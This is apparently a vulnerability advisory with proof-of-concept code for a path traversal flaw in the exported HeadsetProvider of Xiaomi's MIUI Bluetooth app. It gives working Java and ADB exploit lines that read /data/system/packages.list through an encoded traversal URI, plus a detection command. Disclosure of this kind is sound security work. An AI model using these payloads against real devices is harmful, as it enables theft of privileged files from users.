# PoC HI02: MIUI Bluetooth -- File Theft via HeadsetProvider

| Property | Value |
|---|---|
| Severity | HIGH |
| CWE | CWE-22: Path Traversal |
| Package | `com.xiaomi.bluetooth` (sharedUserId=android.uid.bluetooth) |
| Component | `com.android.bluetooth.ble.app.headset.HeadsetProvider` |
| Also exposed | `MiuiBluetoothContentProvider`, `BleSettingsProvider` |
| Verified | July 21, 2026 on Redmi Note 11 (spesn), Android 11, MIUI 13.0.7 |

## Description

The exported `HeadsetProvider` does not validate the resulting `File` object from user-supplied URIs,
allowing path traversal. The app runs with `android:sharedUserId="android.uid.bluetooth"`, granting
access to files that require Bluetooth-level privileges.

**Confirmed on MIUI 13.0.7:** Path traversal reaches the provider code (NullPointerException on file
descriptor, not FileNotFoundException). The provider processes the traversal URI.

## PoC: Java

```java
String targetFile = "/data/system/packages.list";
String encoded = targetFile.replace("/", "%2F");
Uri uri = Uri.parse(
    "content://com.android.bluetooth.ble.app.headset.provider/plugin_update/"
    + "..%2F..%2F..%2F..%2F.." + encoded + "#.test");
InputStream is = getContentResolver().openInputStream(uri);
// Read the file...
```

## PoC: ADB

```bash
adb shell content read --uri \
  "content://com.android.bluetooth.ble.app.headset.provider/plugin_update/..%2F..%2F..%2F..%2F..%2Fdata%2Fsystem%2Fpackages.list%23.test"
```

## Detection

```bash
adb shell dumpsys package com.xiaomi.bluetooth | grep -E "HeadsetProvider|MiuiBluetoothContentProvider|BleSettingsProvider"
```

## Affected Versions

| Android | MIUI | Status |
|---|---|---|
| 11 | 13.0.7 | Path traversal confirmed (VULNERABLE) |
| 12 | 13.x, 14.x | LIKELY VULNERABLE |

## Reference

Oversecured -- 20 Security Issues Found in Xiaomi Devices
